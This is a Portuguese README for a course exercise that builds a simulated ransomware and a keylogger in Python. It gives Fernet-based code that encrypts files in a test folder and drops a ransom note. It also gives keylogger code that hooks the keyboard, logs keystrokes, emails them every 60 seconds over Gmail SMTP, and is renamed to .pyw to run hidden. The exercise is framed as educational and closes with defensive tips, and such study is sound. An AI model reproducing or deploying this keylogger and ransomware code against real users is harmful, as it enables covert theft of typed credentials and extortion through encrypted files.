# Desafio DIO: Simulação de Ransomware e Keylogger em Python

Documentação prática da simulação controlada de **Ransomware** e **Keylogger** em **Python**, realizada em ambiente seguro e com fins exclusivamente educacionais.

> [!NOTE]
> Para consultar o guia rápido de instalação do **Python** e do **VS Code**, acesse o [Guia de Configuração do Ambiente](docs/ambientes/README.md).

---

## Ambiente Utilizado

- **Ferramenta:** **VS Code**
- **Linguagem:** **Python**

### Recursos Instalados

```bash
pip install cryptography
pip install pynput
```

---

## 1. O que é um Malware?

Malware é um *software* malicioso. É qualquer código ou programa projetado para invadir, espionar, corromper, sequestrar ou degradar sistemas, redes ou dados sem o consentimento explícito do dono. Na prática, é o guarda-chuva que engloba desde *scripts* oportunistas até implantes persistentes de alta sofisticação.

Exemplos: Vírus, *Worms*, *Trojans* (Cavalos de Troia), *Ransomware*, *Spyware* e *Infostealers*, *Adware*, *Rootkits*, *Botnets* e *Zombies*, *Fileless Malware* (Malware sem arquivo), *Cryptojackers* e *Wipers*.

Os principais citados na aula foram: **Vírus**, **Worm**, **Spyware** e **Trojan**.

- **Vírus:** depende de uma ação humana ou de um programa hospedeiro (como um executável, *script* ou documento infectado) para se ativar. Quando executado, altera outros arquivos ou sistemas para se replicar.
- **Worm:** se espalha sozinho pela rede ou por falhas de segurança, sem precisar que alguém abra um arquivo. Costuma consumir largura de banda, travar serviços e abrir portas para outros ataques.
- **Spyware:** fica escondido no sistema para coletar informações sem consentimento (como teclas digitadas por *keyloggers*, credenciais, histórico ou dados de tela) e enviá-las a terceiros.
- **Trojan (Cavalo de Troia):** se disfarça de *software* legítimo ou útil (instalador, *crack*, extensão, anexo) para enganar o usuário. Ao ser aberto, executa ações ocultas, como criar *backdoors*, baixar outros malwares ou roubar dados.

Neste desafio, utilizaremos **Ransomware** e **Keylogger**.

---

## Sessão 1: Ransomware Simulado

### 1. Começando a Parte Prática

Inicie o **VS Code** normalmente. Crie uma pasta chamada `Malware` em qualquer lugar do seu computador.

Dentro dela, crie outra pasta chamada `test_files`.

Em `test_files`, crie 2 arquivos chamados `senhas` e `dados_confidenciais`. Não precisa colocar extensão nenhuma do lado se já estiver criando como arquivo de texto simples (`.txt`).

![Estrutura da pasta test_files](images/01-test-files.png)

Escreva o que quiser dentro deles.

![Conteúdo de exemplo no arquivo senhas](images/02-senhas-conteudo.png)

Eles serão usados como os arquivos da vítima que serão encriptados nos testes.

> [!WARNING]
> Execute os testes exclusivamente dentro da pasta `Malware` / `test_files` em ambiente controlado. Nunca execute *scripts* de criptografia em diretórios pessoais ou do sistema sem controle.

---

### 2. Criando o `ransoware.py`

> Script completo disponível em: [scripts/ransoware.py](scripts/ransoware.py)

O *script* é dividido em blocos simples, onde cada função cuida de uma etapa da criptografia simétrica com **AES** (via **Fernet**):

#### Importações

```python
from cryptography.fernet import Fernet
import os
```

Aqui importamos o `Fernet` (da biblioteca `cryptography`), que faz a criptografia simétrica dos arquivos, e o módulo `os`, que permite navegar pelas pastas e encontrar os arquivos no sistema.

#### Bloco 1: Gerar a chave (`gerar_chave`)

```python
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
```

Gera uma chave aleatória de criptografia com `Fernet.generate_key()` e salva ela em um arquivo chamado `chave.key` (em modo binário `"wb"`). Sem essa chave não dá para descriptografar os arquivos depois.

#### Bloco 2: Carregar a chave (`carregar_chaves`)

```python
def carregar_chaves():
    return open("chave.key", "rb").read()
```

Abre o arquivo `chave.key` em modo de leitura binária (`"rb"`) e retorna a chave salva para que o *script* consiga usar na hora de criptografar.

#### Bloco 3: Criptografar um arquivo (`criptografar_arquivo`)

```python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)
```

Recebe o caminho de um arquivo e a chave. Primeiro lê o conteúdo original do arquivo, depois criptografa esses dados usando `f.encrypt(dados)` e, por fim, sobrescreve o mesmo arquivo com o conteúdo já criptografado.

#### Bloco 4: Encontrar os arquivos alvo (`encontrar_arquivos`)

```python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista
```

Usa `os.walk` para percorrer a pasta informada (`test_files`) e montar uma lista com os caminhos dos arquivos encontrados. O `if` evita que o próprio *script* (`ransoware.py`) ou arquivos `.key` sejam criptografados por acidente.

#### Bloco 5: Mensagem de resgate (`criar_mensagem_resgate`)

```python
def criar_mensagem_resgate():
    with open("LEIA-ME.txt", "w") as file:
        file.write("Seus arquivos foram criptografados!\n Para descriptografá-los, envie 1 Bitcoin para o endereço XXXXXX e entre em contato")
```

Cria o arquivo `LEIA-ME.txt` com a mensagem simulando o pedido de resgate após os arquivos serem travados.

#### Bloco 6: Execução principal (`main`)

```python
def main():
    gerar_chave()
    chave = carregar_chaves()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

É a função que junta tudo na ordem certa: gera a chave, carrega a chave, lista os arquivos da pasta `test_files`, criptografa um por um, cria o `LEIA-ME.txt` e mostra no terminal que tudo foi executado.

---

### 3. Criando o `descriptografar.py`

> Script completo disponível em: [scripts/descriptografar.py](scripts/descriptografar.py)

Para reverter a criptografia no ambiente de teste, usamos um segundo *script* que faz o caminho inverso usando a mesma `chave.key`.

#### Carregar a chave e localizar arquivos (`carregar_chave` e `encontrar_arquivos`)

Funcionam da mesma forma que no *script* anterior: carregam a `chave.key` e listam os arquivos dentro de `test_files` (ignorando o `descriptografar.py` e arquivos `.key`).

#### Descriptografar arquivo (`descriptografar_arquivo`)

```python
def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)
```

A diferença principal está na linha `f.decrypt(dados)`: em vez de `encrypt`, usamos `decrypt` com a mesma chave para restaurar o conteúdo original de cada arquivo e gravar de volta.

#### Execução principal (`main`)

```python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos descriptografados com sucesso!")
```

Carrega a chave existente, percorre os arquivos de `test_files`, descriptografa cada um e exibe a confirmação no terminal.

---

### 4. Botando em Prática (Ransomware)

1. Execute `python ransoware.py` no terminal do **VS Code**:

![Executando ransoware.py no terminal](images/03-executar-ransomware.png)

Veja que uma `chave.key` foi criada nos seus arquivos. Ela será usada para descriptografar os dados:

![Arquivo chave.key criado na pasta](images/04-chave-criada.png)

Os arquivos dentro de `test_files` ficam ilegíveis (criptografados):

![Arquivo senhas criptografado](images/05-senhas-criptografado.png)

![Arquivo dados_confidenciais criptografado](images/06-dados-criptografado.png)

Também é criado o arquivo `LEIA-ME.txt`, que traz a mensagem do invasor explicando a situação:

![Arquivo LEIA-ME.txt criado](images/07-leia-me-arquivo.png)

![Conteúdo do arquivo LEIA-ME.txt](images/08-leia-me-conteudo.png)

2. No terminal novamente, use `python descriptografar.py` para revelar as informações criptografadas de volta ao normal.

---

## Sessão 2: Keylogger Simulado

Nesta sessão, simulamos um **Keylogger** em **Python** dividido em dois *scripts*: um que faz o *hooking* do teclado e grava as teclas localmente em um arquivo `log.txt` ([scripts/keylogger.pyw](scripts/keylogger.pyw)) e outro que envia essas capturas periodicamente por **SMTP** ([scripts/keylogger_email.pyw](scripts/keylogger_email.pyw)).

Antes de rodar qualquer um dos *scripts*, é necessário instalar a biblioteca `pynput` (que não vem na biblioteca padrão do **Python**) rodando o comando abaixo no terminal:

```bash
pip install pynput
```

![Instalando pynput com pip](images/09-pip-install-pynput.png)

Ela é a responsável por capturar os eventos de teclado do sistema operacional em tempo real.

---

### 1. Captura Local (`keylogger.pyw`)

> Script completo disponível em: [scripts/keylogger.pyw](scripts/keylogger.pyw)

#### Importações e caminho do log

```python
from pathlib import Path
from pynput import keyboard

LOG_PATH = Path(__file__).resolve().parent / "log.txt"
```

Importamos `Path` para montar o caminho do arquivo `log.txt` na mesma pasta onde o *script* está, e `keyboard` da biblioteca `pynput` para escutar as teclas digitadas no sistema.

#### Teclas ignoradas e acentuação (`IGNORAR` e `DEAD_KEYS`)

```python
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_l,
    ...
}

DEAD_KEYS = {
    "´": {"a": "á", "e": "é", ...},
    "~": {"a": "ã", "o": "õ", ...},
    ...
}
```

- `IGNORAR`: lista de teclas de controle (como `Shift`, `Ctrl`, `Alt`, `Caps Lock`) que não precisam aparecer no texto capturado, deixando o *log* mais limpo.
- `DEAD_KEYS`: dicionário para juntar acentos com as vogais (por exemplo, `´` + `a` vira `á`), evitando que o texto fique quebrado em português.

#### Salvar o log (`salvar_log`)

```python
def salvar_log():
    LOG_PATH.write_text("".join(buffer), encoding="utf-8")
```

Junta todas as teclas guardadas na lista `buffer` e grava no arquivo `log.txt` em **UTF-8**.

#### Tratamento de cada tecla (`on_press`)

```python
def on_press(key):
    ...
    if key == keyboard.Key.space ...:
        buffer.append(" ")
    elif key == keyboard.Key.enter ...:
        buffer.append("\n")
    elif key == keyboard.Key.backspace ...:
        buffer.pop()
    ...
```

Essa função é chamada toda vez que uma tecla é pressionada:
- Ignora as teclas da lista `IGNORAR`.
- Converte teclas especiais para ficar legível (`Espaço` vira `" "`, `Enter` vira quebra de linha `\n`, `Tab` vira `\t`, `Esc` vira `[ESC]` e `Backspace` apaga o último caractere do `buffer`).
- Para letras e números normais, verifica se havia algum acento pendente (`DEAD_KEYS`) e adiciona o caractere final no `buffer`, chamando `salvar_log()` em seguida.

#### Iniciar o listener (`keyboard.Listener`)

```python
with keyboard.Listener(on_press=on_press) as active_listener:
    listener = active_listener
    listener.join()
```

Mantém o programa rodando em segundo plano escutando o teclado continuamente e chamando `on_press` a cada tecla digitada.

---

### 2. Envio Automático por E-mail (`keylogger_email.pyw`)

> Script completo disponível em: [scripts/keylogger_email.pyw](scripts/keylogger_email.pyw)

#### Configurações de e-mail e controle

```python
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM", "email@gmail.com")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO", "email@gmail.com")
SENHA_EMAIL = os.getenv("SENHA_EMAIL", "")

INTERVALO_SEGUNDOS = 60
```

Define os dados de envio usando variáveis de ambiente (`os.getenv`), evitando deixar senhas expostas direto no código, e configura o intervalo de envio para cada `60` segundos. O `threading.Lock()` garante que a leitura e a escrita da variável `log` não dêem conflito entre o teclado e o temporizador.

#### Envio periódico (`enviar_email`)

```python
def enviar_email():
    ...
    if conteudo and SENHA_EMAIL:
        msg = MIMEText(conteudo, _charset="utf-8")
        ...
        with smtplib.SMTP("smtp.gmail.com", 587, timeout=15) as server:
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
```

A cada 60 segundos, pega o que foi digitado até o momento, limpa o `log` e, se houver conteúdo e senha configurada, envia um e-mail via **SMTP** (`smtplib`) com **TLS** ativado (`starttls()`). Se o envio falhar, ele devolve o conteúdo para o `log` para tentar novamente no próximo ciclo.

#### Captura e execução (`on_press` e `main`)

A função `on_press` vai acumulando os caracteres digitados na variável `log`, e a `main()` inicia o temporizador (`threading.Timer`) junto com o `keyboard.Listener`.

> [!IMPORTANT]
> **Nota sobre privacidade:** Por motivos de segurança e privacidade, não foi utilizado nenhum endereço de e-mail real nos testes ou neste repositório. Expor publicamente um e-mail pessoal vinculado às minhas contas pessoais aumentaria a superfície de ataque para *phishing* direcionado, tentativas de invasão e vazamento de dados, portanto o *script* `keylogger_email.pyw` foi mantido exclusivamente com variáveis de ambiente e valores genéricos para fins educacionais.

---

### 3. Executando Silenciosamente (`.pyw`)

No final de tudo, você pode usar o comando abaixo para mudar a extensão do arquivo `.py` para `.pyw` (também dá para fazer manualmente). Essa mudança serve para camuflar o *script* e fazer com que ele rode silenciosamente em segundo plano:

```powershell
ren .\keylogger.py .\keylogger.pyw
```

---

## Conclusão e Dicas de Segurança

A prática mostra como ataques de **Ransomware** e **Keylogger** podem ser construídos com poucas linhas de código usando bibliotecas comuns do **Python**, mas também deixa claro como podemos nos proteger no dia a dia:

- **Antivírus e EDR atualizados:** ajudam a detectar comportamentos suspeitos, como *scripts* tentando criptografar vários arquivos em sequência ou monitorando eventos de teclado em segundo plano.
- **Firewall e monitoramento de rede:** bloqueiam ou alertam conexões de saída inesperadas (como um *script* tentando se comunicar com servidores **SMTP** desconhecidos).
- ***Sandboxing* e ambiente isolado:** sempre teste códigos desconhecidos ou experimentos de estudo em máquinas virtuais ou pastas isoladas, nunca no sistema principal com dados reais.
- **Princípio do menor privilégio:** evite usar o sistema como administrador no dia a dia; isso limita o estrago caso algum malware consiga rodar.
- **Cuidado com credenciais e dados pessoais:** nunca suba senhas, chaves (`chave.key`, *tokens*) ou e-mails vinculados às suas contas pessoais em repositórios públicos; use variáveis de ambiente e `.gitignore`.
- **Conscientização (engenharia social):** a maioria dos malwares entra por links falsos, anexos suspeitos ou *softwares* piratas. Desconfiar antes de clicar continua sendo uma das defesas mais fortes.
